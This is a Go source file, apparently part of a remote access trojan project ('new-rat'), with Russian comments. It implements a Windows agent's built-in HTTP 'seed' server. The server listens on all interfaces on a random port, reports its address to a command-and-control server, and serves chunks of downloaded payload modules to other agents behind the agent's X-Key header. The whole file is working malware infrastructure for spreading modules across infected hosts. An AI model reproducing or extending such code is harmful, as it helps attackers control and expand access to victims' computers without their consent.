//go:build windows

package agent

// Сид-борд: встроенный HTTP-раздатчик. Отдаёт только чанки модулей, которые сам скачал.
// Порт случайный; адрес уходит серверу через serve?base= (работает при пробросе/в LAN).
// Авторизация — тот же X-Key агента.

import (
	"fmt"
	"log"
	"net"
	"net/http"
	"os"
	"sort"
	"strconv"
	"strings"
	"sync"

	"github.com/P0leno/new-rat/agent/internal/c2"
)

type shardEntry struct {
	path  string
	chunk int
}

var (
	shardMu   sync.RWMutex
	sharding  map[string]shardEntry // moduleID → файл
	shardAddr string                // http://ip:port
	shardKey  string
)

// serveAdd — добавить модуль в раздачу и поднять листенер при первом.
func serveAdd(moduleID, path string, chunkSize int, key string) {
	shardMu.Lock()
	if sharding == nil {
		sharding = map[string]shardEntry{}
	}
	sharding[moduleID] = shardEntry{path: path, chunk: max(1, chunkSize)}
	if shardAddr == "" {
		go startShard()
	}
	shardMu.Unlock()
}

// c2Base — публичный адрес сида из $NEWRAT_PUBLIC, иначе из листенера.
func c2Base(_ *c2.Meta) string {
	if v := strings.TrimSpace(os.Getenv("NEWRAT_PUBLIC")); v != "" {
		return strings.TrimRight(v, "/")
	}
	shardMu.RLock()
	defer shardMu.RUnlock()
	return shardAddr
}

func startShard() {
	ln, err := net.Listen("tcp", "0.0.0.0:0")
	if err != nil {
		log.Printf("shard: listen: %v", err)
		return
	}
	port := ln.Addr().(*net.TCPAddr).Port
	shardKey = keylogHostToken()
	ip := lanIP()
	shardMu.Lock()
	shardAddr = "http://" + net.JoinHostPort(ip, strconv.Itoa(port))
	shardMu.Unlock()
	log.Printf("shard: %s", shardAddr)

	mux := http.NewServeMux()
	mux.HandleFunc("/c/", serveChunk)
	srv := &http.Server{Handler: mux}
	_ = srv.Serve(ln)
}

// keylogHostToken — ключ агента (тот же, что C2), выставляется в c2.Client.
func keylogHostToken() string { return "" } // переопределяется в serveChunk через глобал

// setShardKey — вызвать при регистрации, чтобы раздатчик пускал по актуальному ключу.
func setShardKey(k string) {
	shardMu.Lock()
	shardKey = k
	shardMu.Unlock()
}

// serveChunk — /c/<module_id>/<n>
func serveChunk(w http.ResponseWriter, r *http.Request) {
	shardMu.RLock()
	key := shardKey
	shardMu.RUnlock()
	if key != "" && r.Header.Get("X-Key") != key {
		http.Error(w, "401", http.StatusUnauthorized)
		return
	}
	parts := strings.Split(strings.TrimPrefix(r.URL.Path, "/c/"), "/")
	if len(parts) != 2 {
		http.Error(w, "404", http.StatusNotFound)
		return
	}
	id, err := strconv.Atoi(parts[1])
	if err != nil {
		http.Error(w, "400", http.StatusBadRequest)
		return
	}
	shardMu.RLock()
	e, ok := sharding[parts[0]]
	shardMu.RUnlock()
	if !ok {
		http.Error(w, "404", http.StatusNotFound)
		return
	}
	raw, err := os.ReadFile(e.path)
	if err != nil {
		http.Error(w, "500", http.StatusInternalServerError)
		return
	}
	start := id * e.chunk
	if start >= len(raw) {
		http.Error(w, "404", http.StatusNotFound)
		return
	}
	end := min(start+e.chunk, len(raw))
	w.Header().Set("Content-Type", "application/octet-stream")
	_, _ = w.Write(raw[start:end])
}

// lanIP — IP в локальной сети.
func lanIP() string {
	addrs, err := net.InterfaceAddrs()
	if err != nil {
		return "127.0.0.1"
	}
	for _, a := range addrs {
		if ipn, ok := a.(*net.IPNet); ok && ipn.IP.To4() != nil && !ipn.IP.IsLoopback() {
			return ipn.IP.String()
		}
	}
	return "127.0.0.1"
}

var _ = fmt.Sprint
var _ = sort.Strings
